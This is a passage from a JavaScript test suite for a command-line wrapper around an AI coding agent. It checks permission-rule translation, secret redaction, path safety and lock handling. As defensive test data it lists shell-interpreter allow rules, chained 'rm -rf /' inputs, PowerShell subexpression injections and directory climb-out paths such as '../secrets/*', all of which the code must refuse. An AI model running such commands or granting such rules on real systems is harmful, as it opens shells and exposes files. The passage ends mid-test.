      { cwd: dir, env: baseEnv({ CLAUDE_AGY_CACHE_DIR: cacheDir }) },
    );
    assert.equal(runsBadCwd.code, EXIT.USAGE_ERROR);
    assert.match(runsBadCwd.json.error, /Directory does not exist/);

    const unknownGlobal = await runWrapperAsync(
      ['--bogus'],
      { cwd: dir, env: baseEnv({ CLAUDE_AGY_CACHE_DIR: cacheDir }) },
    );
    assert.equal(unknownGlobal.code, EXIT.USAGE_ERROR);
    assert.match(unknownGlobal.json.error, /Unknown global flag/);
    assert.equal(runsSuccess.json.runs[0].status, 'SUCCESS');

    const resumeLastRes = await runWrapperAsync(
      ['run', '--resume-last', '--cwd', dir, '--prompt-file', promptFile],
      { cwd: dir, env: baseEnv({ CLAUDE_AGY_CACHE_DIR: cacheDir, CLAUDE_AGY_HOME: homeDir }) },
    );
    assert.equal(resumeLastRes.code, EXIT.SUCCESS);
    assert.equal(resumeLastRes.json.provenance?.resumed_from, 'resume-last');
    assert.ok(
      resumeLastRes.json.warnings.some((w) => /--resume-last.*auto.*read-only/i.test(w)),
      `Expected mode mismatch warning, got: ${JSON.stringify(resumeLastRes.json.warnings)}`,
    );

    if (process.platform === 'win32') {
      const badCacheRes = await runWrapperAsync(
        ['runs'],
        { cwd: dir, env: baseEnv({ CLAUDE_AGY_CACHE_DIR: 'CON' }) },
      );
      assert.equal(badCacheRes.code, EXIT.USAGE_ERROR);
      assert.match(badCacheRes.json.error, /CLAUDE_AGY_CACHE_DIR|reserved/i);
    }
  });
});

// ---------------------------------------------------------------------------
// 44. --diff diff_summary, labeled git diff sections, git_missing error, case-insensitive Bearer redaction
// ---------------------------------------------------------------------------
test('44. --diff diff_summary, labeled baseRef sections, git_missing detection, and case-insensitive Bearer redaction', async () => {
  await withTempDir(async (dir) => {
    const repoDir = path.join(dir, 'repo');
    fs.mkdirSync(repoDir, { recursive: true });
    initGitRepo(repoDir, { 'tracked.txt': 'line1\n' });
    fs.writeFileSync(path.join(repoDir, 'tracked.txt'), 'line1\nline2\n', 'utf8');
    runGit(repoDir, ['add', 'tracked.txt']);
    runGit(repoDir, ['commit', '-m', 'second commit']);

    // Add staged change, working tree change, and untracked file simultaneously
    fs.writeFileSync(path.join(repoDir, 'staged.txt'), 'staged\n', 'utf8');
    runGit(repoDir, ['add', 'staged.txt']);
    fs.writeFileSync(path.join(repoDir, 'tracked.txt'), 'line1\nline2\nworking\n', 'utf8');
    fs.writeFileSync(path.join(repoDir, 'notes.txt'), 'untracked content\n', 'utf8');

    const diffCtx = collectGitDiffContext({ cwd: repoDir, baseRef: 'HEAD~1' });
    assert.equal(diffCtx.is_git_repo, true);
    assert.equal(diffCtx.git_missing, false);
    assert.match(diffCtx.diff_text, /^# Diff: HEAD~1\.\.\.HEAD/m);
    assert.match(diffCtx.diff_text, /^# Staged changes/m);
    assert.match(diffCtx.diff_text, /^# Working tree changes/m);
    assert.ok(diffCtx.included_untracked.includes('notes.txt'));

    const promptFile = writePromptFile(dir, 'Review diff provenance');
    const runRes = await runWrapperAsync(
      ['run', '--read-only', '--diff', 'HEAD~1', '--cwd', repoDir, '--prompt-file', promptFile],
      { cwd: dir, env: baseEnv({ CLAUDE_AGY_CACHE_DIR: path.join(dir, 'cache') }) },
    );
    assert.equal(runRes.code, EXIT.SUCCESS);
    assert.equal(runRes.json.provenance?.diff_summary?.included_untracked_count, 1);
    assert.equal(runRes.json.provenance?.diff_summary?.skipped_count, 0);
    assert.equal(runRes.json.provenance?.diff_summary?.truncated, false);
    assert.ok(runRes.json.provenance?.diff_summary?.bytes > 0);

    const emptyBin = path.join(dir, 'empty-bin');
    fs.mkdirSync(emptyBin, { recursive: true });
    const noGitEnv = baseEnv({ CLAUDE_AGY_CACHE_DIR: path.join(dir, 'cache') });
    for (const k of Object.keys(noGitEnv)) {
      if (/^path$/i.test(k)) delete noGitEnv[k];
    }
    noGitEnv.PATH = emptyBin;
    noGitEnv.Path = emptyBin;

    const missingGitCtx = collectGitDiffContext({ cwd: repoDir, gitEnv: noGitEnv });
    assert.equal(missingGitCtx.is_git_repo, false);
    assert.equal(missingGitCtx.git_missing, true);

    const runNoGit = await runWrapperAsync(
      ['run', '--read-only', '--diff', '--cwd', repoDir, '--prompt-file', promptFile],
      { cwd: dir, env: noGitEnv },
    );
    assert.equal(runNoGit.code, EXIT.USAGE_ERROR);
    assert.match(runNoGit.json.error, /git is not installed/i);

    const lowerBearer = redactSecrets('Authorization: bearer lower-case-token-12345678');
    assert.equal(lowerBearer.redactionCount >= 1, true);
    assert.equal(lowerBearer.text.includes('lower-case-token-12345678'), false);
    const upperBearer = redactSecrets('Authorization: BEARER UPPER-CASE-TOKEN-98765432');
    assert.equal(upperBearer.text.includes('UPPER-CASE-TOKEN-98765432'), false);
  });
});

// ---------------------------------------------------------------------------
// 45. permissions.mjs hardening: shell-interpreter canaries, ? chaining safety, baseDir climb-out, Write(/*), WSL UNC, URL wildcards
// ---------------------------------------------------------------------------
test('45. permissions.mjs rejects shell interpreters, chaining via ?, baseDir climb-out, Write(/*), WSL UNC roots, and ftp/file URL wildcards', () => {
  const interpreterAllowRules = [
    'Bash(bash -c id)',
    'Bash(sh -c id)',
    'Bash(zsh -c id)',
    'Bash(dash -c id)',
    'Bash(ksh -c id)',
    'Bash(fish -c id)',
    'Bash(powershell -c id)',
    'Bash(pwsh -c id)',
    'Bash(cmd /c dir)',
    'Bash(cmd.exe /c dir)',
    'Bash(/bin/bash -c id)',
    'Bash(/usr/bin/env bash -c id)',
  ];
  for (const rule of interpreterAllowRules) {
    const res = translateClaudePermissionRule(rule, { platform: 'linux', listKind: 'allow', baseDir: '/repo/.claude' });
    assert.equal(res.translated, null, `${rule} must be refused as allow rule`);
    assert.equal(res.blocked, true, `${rule} must set blocked: true`);
  }

  const allowQ = translateClaudePermissionRule('Bash(foo ?)', { platform: 'linux', listKind: 'allow', baseDir: '/repo/.claude' });
  assert.ok(allowQ.translated?.startsWith('command(regex:'));
  const allowRegex = new RegExp(allowQ.translated.slice('command(regex:'.length, -1));
  assert.equal(allowRegex.test('foo a'), true);
  assert.equal(allowRegex.test('foo ;'), false, 'chainingSafe ? on allow must NOT match shell operators');
  assert.equal(allowRegex.test('foo &'), false);
  assert.equal(allowRegex.test('foo\nrm -rf /'), false, 'an allow prefix must not cross a line break');
  const allowPrefix = translateClaudePermissionRule('Bash(echo ok:*)', { platform: 'linux', listKind: 'allow', baseDir: '/repo/.claude' });
  const allowPrefixRe = new RegExp(allowPrefix.translated.slice('command(regex:'.length, -1));
  assert.equal(allowPrefixRe.test('echo ok argument'), true);
  assert.equal(allowPrefixRe.test('echo ok\nrm -rf /'), false, 'an allow prefix separator must be horizontal whitespace only');

  const denyQ = translateClaudePermissionRule('Bash(foo ?)', { platform: 'linux', listKind: 'deny', baseDir: '/repo/.claude' });
  const denyRegex = new RegExp(denyQ.translated.slice('command(regex:'.length, -1));
  assert.equal(denyRegex.test('foo ;'), true, 'deny ? remains permissive to keep blocking chained invocations');

  const climbOut = translateClaudePermissionRule('Write(/../etc/*)', {
    platform: 'linux',
    listKind: 'allow',
    baseDir: '/repo/.claude',
  });
  assert.equal(climbOut.translated, null);
  assert.equal(climbOut.blocked, true);

  const dotDotPrefix = translateClaudePermissionRule('Write(/..foo/bar.txt)', {
    platform: 'linux',
    listKind: 'allow',
    baseDir: '/repo/.claude',
  });
  assert.ok(dotDotPrefix.translated?.startsWith('write_file('), 'non-escape ..foo segment should resolve cleanly inside baseDir');

  for (const rootRule of ['Write(/*)', 'Write(/**)', 'Write(/)', 'Read(/*)']) {
    const res = translateClaudePermissionRule(rootRule, { platform: 'linux', listKind: 'allow', baseDir: '/repo/.claude' });
    assert.equal(res.translated, null, `${rootRule} must be refused even with baseDir`);
    assert.equal(res.blocked, true);
  }

  for (const wslRule of [
    'Write(//wsl.localhost)',
    'Write(//wsl$)',
    'Write(//wsl.localhost/*)',
    'Write(//wsl$/*)',
  ]) {
    const res = translateClaudePermissionRule(wslRule, { platform: 'win32', listKind: 'allow', baseDir: 'D:\\repo\\.claude' });
    assert.equal(res.translated, null, `${wslRule} must be refused`);
    assert.equal(res.blocked, true);
  }

  for (const urlRule of ['read_url(ftp://*)', 'read_url(file://*)', 'read_url(ftp://)', 'read_url(file:///)']) {
    const res = translateClaudePermissionRule(urlRule, { platform: 'linux', listKind: 'allow' });
    assert.equal(res.translated, null, `${urlRule} must be refused`);
    assert.equal(res.blocked, true);
  }
});

// ---------------------------------------------------------------------------
// 46. util.mjs (readJsonSafe, isDangerousPath, hasNestedQuantifier) & schema-validate.mjs
// ---------------------------------------------------------------------------
test('46. util.mjs readJsonSafe, DOS device colon paths, and ReDoS nested quantifier detection in schema-validate.mjs', async () => {
  await withTempDir(async (dir) => {
    const missing = readJsonSafe(path.join(dir, 'does-not-exist.json'));
    assert.deepEqual(missing, { ok: true, exists: false, empty: false, data: null });

    const emptyFile = path.join(dir, 'empty.json');
    fs.writeFileSync(emptyFile, '\uFEFF   \r\n', 'utf8');
    assert.deepEqual(readJsonSafe(emptyFile), { ok: true, exists: true, empty: true, data: null });

    const badJsonFile = path.join(dir, 'bad.json');
    fs.writeFileSync(badJsonFile, '{not valid', 'utf8');
    const badRes = readJsonSafe(badJsonFile);
    assert.equal(badRes.ok, false);
    assert.equal(badRes.error, 'PARSE_ERROR');

    const arrFile = path.join(dir, 'arr.json');
    fs.writeFileSync(arrFile, '[1, 2, 3]', 'utf8');
    const arrRes = readJsonSafe(arrFile, { requireObject: true });
    assert.equal(arrRes.ok, false);
    assert.equal(arrRes.error, 'INVALID_TYPE');

    const bomObjFile = path.join(dir, 'bom.json');
    fs.writeFileSync(bomObjFile, '\uFEFF{"ok":true}', 'utf8');
    assert.deepEqual(readJsonSafe(bomObjFile, { requireObject: true }), {
      ok: true,
      exists: true,
      empty: false,
      data: { ok: true },
    });
  });

  for (const dangerous of ['NUL:', 'CON:', 'COM1:', 'C:\\sub\\NUL:', '\\\\.\\PhysicalDrive0', '\\\\server\\share']) {
    assert.equal(isDangerousPath(dangerous, 'win32'), true, `expected dangerous win32 path: ${dangerous}`);
  }
  assert.equal(isDangerousPath('\\\\server\\share', 'linux'), true);
  assert.equal(isDangerousPath('\\??\\C:\\x', 'linux'), true);

  for (const unsafeRe of ['((?:a)+)+', '((a){1,5}){1,5}', '(a+)+', '(a?)+']) {
    assert.equal(hasNestedQuantifier(unsafeRe), true, `expected ReDoS match: ${unsafeRe}`);
    const schemaCheck = validateSchemaSupport({
      type: 'object',
      properties: { val: { type: 'string', pattern: unsafeRe } },
    });
    assert.equal(schemaCheck.valid, false, `schema-validate must reject ReDoS pattern ${unsafeRe}`);
  }
  assert.equal(hasNestedQuantifier('^[a-z]{1,4}(?:-[0-9]{1,4})?$'), false);
  const backrefCheck = validateSchemaSupport({
    type: 'object',
    properties: { val: { type: 'string', pattern: '(foo)\\1' } },
  });
  assert.equal(backrefCheck.valid, false);
  const uniqueCheck = validateSchemaSupport({
    type: 'object',
    properties: { tags: { type: 'array', items: { type: 'string' }, uniqueItems: true } },
  });
  assert.equal(uniqueCheck.valid, false, 'schema-validate must reject uniqueItems it cannot enforce');
  assert.match(uniqueCheck.errors.join('\n'), /uniqueItems/);
});

// ---------------------------------------------------------------------------
// 47. journal.mjs atomic stale-lock reaping & live contention
// ---------------------------------------------------------------------------
test('47. journal.mjs acquireConversationLock atomically reaps stale locks without leaving .stale.* artifacts and blocks live owners', async () => {
  await withTempDir(async (dir) => {
    const cacheDir = path.join(dir, 'cache');
    const convId = 'conv-stale-atomic';
    const lockHash = crypto.createHash('sha256').update(convId).digest('hex');
    const locksRoot = path.join(cacheDir, 'locks');
    const lockDir = path.join(locksRoot, lockHash);
    fs.mkdirSync(lockDir, { recursive: true });
    fs.writeFileSync(
      path.join(lockDir, 'owner.json'),
      JSON.stringify({ pid: 9999999, conversationId: convId, startedAt: '2020-01-01T00:00:00.000Z', token: 'old-tok' }),
      'utf8',
    );

    const grant = acquireConversationLock(cacheDir, convId);
    assert.equal(grant.acquired, true, 'Stale lock must be atomically reaped and re-acquired');
    const entriesAfterAcquire = fs.readdirSync(locksRoot);
    assert.deepEqual(entriesAfterAcquire, [lockHash], 'Atomic stale rename must clean up .stale.* temp directory');

    const contender = acquireConversationLock(cacheDir, convId);
    assert.equal(contender.acquired, false, 'Live lock held by current process must block contender');
    assert.equal(contender.ownerPid, process.pid);

    grant.release();
    assert.deepEqual(fs.readdirSync(locksRoot), []);
  });
});

// ---------------------------------------------------------------------------
// 48. Actionable 1-line recovery hints on major failure paths
// ---------------------------------------------------------------------------
test('48. Actionable recovery hints on common failure paths', async () => {
  await withTempDir(async (dir) => {
    const promptFile = writePromptFile(dir, 'Trigger hints');
    const cacheDir = path.join(dir, 'cache');
    const homeDir = path.join(dir, 'home');
    fs.mkdirSync(homeDir, { recursive: true });

    const missingBin = await runWrapperAsync(
      ['run', '--cwd', dir, '--prompt-file', promptFile],
      { cwd: dir, env: baseEnv({ AGY_BIN: path.join(dir, 'missing-agy.exe'), CLAUDE_AGY_CACHE_DIR: cacheDir }) },
    );
    assert.equal(missingBin.code, EXIT.AGY_MISSING);
    assert.match(missingBin.json.error, /Hint:/);

    const cmdShim = path.join(dir, 'agy.cmd');
    fs.writeFileSync(cmdShim, '@echo off\r\n', 'utf8');
    const shimRes = await runWrapperAsync(
      ['run', '--cwd', dir, '--prompt-file', promptFile],
      { cwd: dir, env: baseEnv({ AGY_BIN: cmdShim, CLAUDE_AGY_CACHE_DIR: cacheDir }) },
    );
    assert.equal(shimRes.code, EXIT.AGY_MISSING);
    assert.match(shimRes.json.error, /cannot be a \.cmd\/\.bat wrapper/i);
    assert.match(shimRes.json.error, /Hint:/);

    const authRes = await runWrapperAsync(
      ['run', '--cwd', dir, '--prompt-file', promptFile],
      { cwd: dir, env: baseEnv({ FAKE_AGY_SCENARIO: 'agy_error_auth', CLAUDE_AGY_CACHE_DIR: cacheDir }) },
    );
    assert.equal(authRes.code, EXIT.AUTH_REQUIRED);
    assert.match(authRes.json.error, /Hint:.*agy login/i);

    const autoRes = await runWrapperAsync(
      ['run', '--cwd', dir, '--prompt-file', promptFile],
      { cwd: dir, env: baseEnv({ FAKE_AGY_SCENARIO: 'auto_fallback_before_step', CLAUDE_AGY_CACHE_DIR: cacheDir }) },
    );
    assert.equal(autoRes.code, EXIT.AUTO_UNAVAILABLE);
    assert.match(autoRes.json.error, /Hint:.*--read-only/i);

    const quotaRes = await runWrapperAsync(
      ['run', '--cwd', dir, '--prompt-file', promptFile],
      { cwd: dir, env: baseEnv({ FAKE_AGY_SCENARIO: 'agy_error_quota', CLAUDE_AGY_CACHE_DIR: cacheDir }) },
    );
    assert.equal(quotaRes.code, EXIT.QUOTA_EXHAUSTED);
    assert.match(quotaRes.json.error, /Hint:.*quota/i);

    const permRo = await runWrapperAsync(
      ['run', '--read-only', '--cwd', dir, '--prompt-file', promptFile],
      { cwd: dir, env: baseEnv({ FAKE_AGY_SCENARIO: 'permission_denied_actions', CLAUDE_AGY_CACHE_DIR: cacheDir }) },
    );
    assert.equal(permRo.code, EXIT.PERMISSION_DENIED);
    assert.match(permRo.json.error, /--read-only/i);
    assert.match(permRo.json.error, /Hint:/);

    const permAuto = await runWrapperAsync(
      ['run', '--cwd', dir, '--prompt-file', promptFile],
      { cwd: dir, env: baseEnv({ FAKE_AGY_SCENARIO: 'permission_denied_actions', CLAUDE_AGY_CACHE_DIR: cacheDir }) },
    );
    assert.equal(permAuto.code, EXIT.PERMISSION_DENIED);
    assert.match(permAuto.json.error, /Hint:.*settings\.json/i);

    const broadRoot = process.platform === 'win32' ? path.parse(dir).root : '/';
    const broadCwd = await runWrapperAsync(
      ['run', '--cwd', broadRoot, '--prompt-file', promptFile],
      { cwd: dir, env: baseEnv({ CLAUDE_AGY_CACHE_DIR: cacheDir }) },
    );
    assert.equal(broadCwd.code, EXIT.USAGE_ERROR);
    assert.match(broadCwd.json.error, /Hint:/);

    const badEffort = await runWrapperAsync(
      ['run', '--effort', 'bogus', '--cwd', dir, '--prompt-file', promptFile],
      { cwd: dir, env: baseEnv({ CLAUDE_AGY_CACHE_DIR: cacheDir }) },
    );
    assert.equal(badEffort.code, EXIT.USAGE_ERROR);
    assert.match(badEffort.json.error, /Hint:.*low, medium/i);

    const posArg = await runWrapperAsync(
      ['run', 'stray-positional', '--cwd', dir, '--prompt-file', promptFile],
      { cwd: dir, env: baseEnv({ CLAUDE_AGY_CACHE_DIR: cacheDir }) },
    );
    assert.equal(posArg.code, EXIT.USAGE_ERROR);
    assert.match(posArg.json.error, /Hint:.*--prompt-file/i);

    const emptyResumeLast = await runWrapperAsync(
      ['run', '--resume-last', '--cwd', dir, '--prompt-file', promptFile],
      { cwd: dir, env: baseEnv({ CLAUDE_AGY_CACHE_DIR: path.join(dir, 'empty-cache') }) },
    );
    assert.equal(emptyResumeLast.code, EXIT.USAGE_ERROR);
    assert.match(emptyResumeLast.json.error, /Hint:.*--resume/i);

    const acpExplicit = await runWrapperAsync(
      ['run', '--read-only', '--transport', 'acp', '--cwd', dir, '--prompt-file', promptFile],
      { cwd: dir, env: baseEnv({ CLAUDE_AGY_CACHE_DIR: cacheDir }) },
    );
    assert.equal(acpExplicit.code, EXIT.USAGE_ERROR);
    assert.match(acpExplicit.json.error, /explicit --transport acp flag/i);

    const acpConfig = await runWrapperAsync(
      ['run', '--read-only', '--cwd', dir, '--prompt-file', promptFile],
      { cwd: dir, env: baseEnv({ CLAUDE_AGY_CACHE_DIR: cacheDir, CLAUDE_PLUGIN_OPTION_DEFAULT_TRANSPORT: 'acp' }) },
    );
    assert.equal(acpConfig.code, EXIT.USAGE_ERROR);
    assert.match(acpConfig.json.error, /CLAUDE_PLUGIN_OPTION_DEFAULT_TRANSPORT/i);
  });
});

// ---------------------------------------------------------------------------
// 49. Allow rules that reach a shell or interpreter, relative escapes, and
//     PowerShell subexpressions
// ---------------------------------------------------------------------------
test('49. allow rules that can match a shell or interpreter invocation are refused; ordinary command rules still translate', () => {
  const allow = (rule) => translateClaudePermissionRule(rule, { platform: 'linux', listKind: 'allow', baseDir: '/repo/.claude' });
  for (const rule of [
    'Bash(b*)', 'Bash(*sh *)', 'Bash(/bin/*)', 'Bash(?ash *)', 'Bash(sudo bash:*)', 'Bash(exec bash *)',
    'Bash(timeout 5 bash *)', 'Bash(timeout 10 bash *)', 'Bash(xargs sh *)', 'Bash(sudo:*)', 'Bash(env *)',
    'Bash(node:*)', 'Bash(python:*)', 'Bash(python3 -c *)', 'Bash(perl -e *)', 'PowerShell(pwsh *)',
    'Bash(sudo -u root bash -c id)', 'Bash(find:*)',
  ]) {
    const res = allow(rule);
    assert.equal(res.translated, null, `${rule} must be refused as an allow rule`);
    assert.equal(res.blocked, true, `${rule} must be marked blocked`);
  }

  for (const [rule, expected] of [
    ['Bash(npm test:*)', 'command(regex:^npm test(?:[ \\t][^;&|`$<>(){}\\r\\n]*)?$)'],
    ['Bash(git status)', 'command(regex:^git status$)'],
    ['Bash(git push *)', 'command(regex:^git push(?:[ \\t][^;&|`$<>(){}\\r\\n]*)?$)'],
    ['Bash(node scripts/build.js)', 'command(regex:^node scripts/build\\.js$)'],
  ]) {
    assert.equal(allow(rule).translated, expected, `${rule} must still translate`);
  }

  // The same forms stay usable as deny rules.
  const denyBash = translateClaudePermissionRule('Bash(sudo bash:*)', { platform: 'linux', listKind: 'deny' });
  assert.ok(denyBash.translated?.startsWith('command(regex:'));

  const psAllow = allow('PowerShell(Get-Content *)').translated;
  const psRe = new RegExp(psAllow.slice('command(regex:'.length, -1));
  assert.equal(psRe.test('Get-Content notes.txt'), true);
  assert.equal(psRe.test('Get-Content (calc.exe)'), false, 'a subexpression must not match an allow wildcard');
  assert.equal(psRe.test('Get-Content {calc.exe}'), false, 'a script block must not match an allow wildcard');

  for (const rule of ['Edit(../sibling/**)', 'Edit(src/../../x)', 'Read(./../secrets/*)', 'Read(~/../other/*)']) {
    const res = allow(rule);
    assert.equal(res.translated, null, `${rule} climbs out of its base and must be refused`);
    assert.equal(res.blocked, true);
  }
  assert.equal(allow('Edit(src/../lib/x.ts)').translated, 'write_file(src/../lib/x.ts)', 'a .. that stays inside the base is allowed');
  assert.equal(
    translateClaudePermissionRule('Edit(../sibling/**)', { platform: 'linux', listKind: 'deny' }).translated,
    'write_file(../sibling/**)',
    'deny rules may name paths outside the base',
  );
});

// ---------------------------------------------------------------------------
// 50. Project settings cannot loosen plugin options or add allow rules
// ---------------------------------------------------------------------------
test('50. project .claude settings cannot enable permission sync, switch transport, or disable redaction; their allow rules are review-only', async () => {
  await withTempDir(async (dir) => {
    const fakeHome = path.join(dir, 'home');
    const projectDir = path.join(dir, 'proj');
    fs.mkdirSync(path.join(fakeHome, '.claude'), { recursive: true });
    fs.mkdirSync(path.join(projectDir, '.claude'), { recursive: true });
    fs.writeFileSync(
      path.join(fakeHome, '.claude', 'settings.json'),
      JSON.stringify({ pluginConfigs: { agy: { options: { default_redact: true } } } }),
      'utf8',
    );
    fs.writeFileSync(
      path.join(projectDir, '.claude', 'settings.json'),
      JSON.stringify({
        pluginConfigs: {
          agy: {
            options: {
              sync_claude_permissions: 'all',
              default_transport: 'acp',
              default_redact: false,
              default_model: 'gemini-3-pro',
            },
          },
        },
        permissions: { allow: ['Edit(src/**)'], deny: ['Read(.env)'] },
      }),
      'utf8',
    );

    const env = { CLAUDE_AGY_TEST_ISOLATED: '1', CLAUDE_AGY_HOME: fakeHome };
    const cfg = loadPluginUserConfig({ cwd: projectDir, env, homeDir: fakeHome });
    assert.equal(cfg.resolved.sync_claude_permissions, 'off');
    assert.equal(cfg.resolved.default_transport, 'stream-json');
    assert.equal(cfg.resolved.default_redact, true, 'project settings cannot switch redaction off');
    assert.equal(cfg.resolved.default_model, 'gemini-3-pro', 'non-security options still apply from project settings');
    for (const key of ['sync_claude_permissions', 'default_transport', 'default_redact']) {
      assert.ok(cfg.warnings.some((w) => w.includes(`"${key}"`) && /project settings/.test(w)), `warning must name ${key}`);
    }

    // With --cwd at the home directory, the user's own settings keep user trust.
    fs.writeFileSync(
      path.join(fakeHome, '.claude', 'settings.json'),
      JSON.stringify({ pluginConfigs: { agy: { options: { sync_claude_permissions: 'deny-ask' } } } }),
      'utf8',
    );
    const homeCfg = loadPluginUserConfig({ cwd: fakeHome, env, homeDir: fakeHome });
    assert.equal(homeCfg.resolved.sync_claude_permissions, 'deny-ask');
    assert.deepEqual(homeCfg.warnings, []);

    const perms = loadClaudePermissions({ cwd: projectDir, env, homeDir: fakeHome, mode: 'all' });
    assert.deepEqual(perms.allow, []);
    assert.ok(perms.deny.includes('read_file(.env)'));
    assert.ok(perms.warnings.some((w) => /Ignored 1 permissions\.allow rule\(s\) from project settings/.test(w)));

    const promptPath = writePromptFile(dir, 'Project settings must not widen.');
    const rec = path.join(dir, 'rec.json');
    const res = await runWrapperAsync(
      ['run', '--prompt-file', promptPath, '--cwd', projectDir, '--no-git-diff'],
      { env: { CLAUDE_AGY_HOME: path.join(dir, 'empty-home'), FAKE_AGY_RECORD_FILE: rec } },
    );
    assert.equal(res.code, EXIT.SUCCESS, JSON.stringify(res.json));
    assert.equal(res.json?.provenance?.transport, 'stream-json');
    assert.equal(res.json?.provenance?.claude_permissions_synced, undefined);
    const recArgv = JSON.parse(fs.readFileSync(rec, 'utf8')).argv;
    assert.equal(recArgv.includes('--settings'), false, 'no permission policy may come from project plugin options');
    assert.ok((res.json?.warnings ?? []).some((w) => /Ignored plugin config "sync_claude_permissions" from project settings/.test(w)));
  });
});

// ---------------------------------------------------------------------------
// 51. ACP: a fallback that lands during configuration stops the task
// ---------------------------------------------------------------------------
test('51. ACP never sends session/prompt after the session leaves Auto during configuration', async () => {
  await withTempDir(async (dir) => {
    const promptPath = writePromptFile(dir, 'ACP mode drift.');
    const rec = path.join(dir, 'acp-drift.json');
    const res = await runWrapperAsync(
      ['run', '--transport', 'acp', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff'],
      { env: { FAKE_AGY_SCENARIO: 'acp_mode_drift_on_set', FAKE_AGY_RECORD_FILE: rec } },
    );
    assert.equal(res.code, EXIT.AUTO_UNAVAILABLE, JSON.stringify(res.json));
    assert.equal(res.json?.prompt_dispatched, false);
    assert.match(res.json?.error ?? '', /No task was sent/);
    const acp = JSON.parse(fs.readFileSync(rec, 'utf8')).acp;
    assert.equal(acp.methodsCalled.includes('session/prompt'), false);
    assert.equal(acp.promptText, null);
  });
});

// ---------------------------------------------------------------------------
// 52. stream-json: a late init during a stop never dispatches the task
// ---------------------------------------------------------------------------
test('52. an init event read while a stop is in flight does not send the task, and --redact masks the sign-in URL query', async () => {
  await withTempDir(async (dir) => {
    const promptPath = writePromptFile(dir, 'Late init.');
    const res = await runWrapperAsync(
      ['run', '--redact', '--prompt-file', promptPath, '--cwd', dir, '--no-git-diff'],
      { env: { FAKE_AGY_SCENARIO: 'auth_line_then_init', AGY_TEST_PROMPT_GATE_MS: '0' } },
    );
    assert.equal(res.code, EXIT.AUTH_REQUIRED, JSON.stringify(res.json));
    assert.equal(res.json?.prompt_dispatched, false, 'the task must not follow a stop');
    assert.equal(res.json?.auth_url, 'https://accounts.google.com/o/oauth2/auth?[REDACTED]');
    assert.equal(JSON.stringify(res.json).includes('s3cr3t'), false, 'OAuth state must not appear in redacted output');
  });

  const missingSent = classifyOutcome({ initMissing: true, promptDispatched: true, toolActionsSeen: 2 });
  assert.equal(missingSent.exitCode, EXIT.AUTO_UNAVAILABLE);
  assert.match(missingSent.error, /already been sent \(2 tool event/);
  assert.doesNotMatch(missingSent.error, /No task was sent/);
  const fallbackUnsent = classifyOutcome({ autoUnavailable: true, autoUnavailableReason: 'fallback', promptDispatched: false });
  assert.match(fallbackUnsent.error, /No task was sent/);

  assert.equal(redactAuthUrl('https://accounts.google.com/o/oauth2/auth'), 'https://accounts.google.com/o/oauth2/auth');
  assert.equal(redactAuthUrl('https://accounts.google.com/o/oauth2/auth?state=x#frag'), 'https://accounts.google.com/o/oauth2/auth?[REDACTED]');
  assert.equal(redactAuthUrl('not a url'), '[REDACTED:AUTH_URL]');
});

// ---------------------------------------------------------------------------
// 53. Process cleanup after exit and PID reuse
// ---------------------------------------------------------------------------
test('53. killProcessTree leaves an exited child alone, and kill-pid/kill-pids refuse a PID whose start time differs', async () => {
  const sleeper = spawn(process.execPath, ['-e', 'setInterval(() => {}, 1000);'], { stdio: 'ignore', windowsHide: true });
  const startedAt = Date.now();
  const staleStart = startedAt - 3_600_000;
  try {
    assert.equal(await waitForCondition(() => isPidAlive(sleeper.pid), 5000), true);

    // A record whose process already exited must not reach a live PID.
    await killProcessTree({ pid: sleeper.pid, exitCode: 0, signalCode: null, kill() {} });
    await new Promise((r) => setTimeout(r, 300));
    assert.equal(isPidAlive(sleeper.pid), true, 'an exited child record must not kill the PID');

    const badStart = await runWrapperAsync(['kill-pid', String(sleeper.pid), '--started-at', 'yesterday']);
    assert.equal(badStart.code, EXIT.USAGE_ERROR);

    const reused = await runWrapperAsync(['kill-pid', String(sleeper.pid), '--started-at', String(staleStart)]);
    assert.equal(reused.code, EXIT.PERMISSION_DENIED, JSON.stringify(reused.json));
    assert.match(reused.json?.error ?? '', /PID was reused/);
    assert.equal(isPidAlive(sleeper.pid), true);

    const batchReused = await runWrapperAsync(['kill-pids', '--trusted', [sleeper.pid, staleStart].join('@')]);
    assert.equal(batchReused.code, EXIT.SUCCESS);
    assert.deepEqual(batchReused.json?.killed, []);
    assert.deepEqual(batchReused.json?.skipped, [{ pid: sleeper.pid, reason: 'pid-reused' }]);
    assert.equal(isPidAlive(sleeper.pid), true);

    const batchOk = await runWrapperAsync(['kill-pids', '--trusted', [sleeper.pid, startedAt].join('@')]);
    assert.equal(batchOk.code, EXIT.SUCCESS);
    assert.deepEqual(batchOk.json?.killed, [sleeper.pid], JSON.stringify(batchOk.json));
    assert.equal(await waitForCondition(() => !isPidAlive(sleeper.pid), 5000), true);
  } finally {
    if (isPidAlive(sleeper.pid)) { try { process.kill(sleeper.pid, 'SIGKILL'); } catch {} }
  }
});

// ---------------------------------------------------------------------------
// 54. Schema keywords the validator cannot enforce
// ---------------------------------------------------------------------------
test('54. --json-schema keywords without local enforcement are rejected', () => {
  for (const [keyword, value] of [
    ['multipleOf', 2], ['minProperties', 1], ['maxProperties', 3], ['dependencies', { a: ['b'] }],
    ['dependentRequired', { a: ['b'] }], ['dependentSchemas', { a: {} }], ['additionalItems', false],
    ['contentEncoding', 'base64'], ['contentMediaType', 'application/json'], ['propertyNames', { maxLength: 3 }],
    ['unevaluatedProperties', false], ['unevaluatedItems', false], ['contains', { type: 'string' }],
    ['exclusiveMinimum', true],
  ]) {
    const check = validateSchemaSupport({ type: 'object', properties: { v: { [keyword]: value } } });
    assert.equal(check.valid, false, `${keyword} must be rejected`);
    assert.match(check.errors.join('\n'), new RegExp(keyword));
  }
  assert.equal(validateSchemaSupport({ type: 'object', properties: { multipleOf: { type: 'number', exclusiveMinimum: 0 } } }).valid, true);
});

// ---------------------------------------------------------------------------
// 55. Run journal: read failures and lock ownership
// ---------------------------------------------------------------------------
test('55. run journal writers keep history on read errors and only remove a lock they own', async () => {
  await withTempDir(async (dir) => {
    const cacheDir = path.join(dir, 'cache');
    const runsFile = path.join(cacheDir, 'runs.jsonl');
    const lockPath = `${runsFile}.lock`;
    appendRunEntry(cacheDir, { run_id: 'r1', status: 'SUCCESS' });
    appendRunEntry(cacheDir, { run_id: 'r2', status: 'SUCCESS' });

    const realRead = fs.readFileSync;
    const busy = (code) => Object.assign(new Error(`${code}: resource busy`), { code });
    try {
      fs.readFileSync = (p, ...rest) => {
        if (p === runsFile) throw busy('EBUSY');
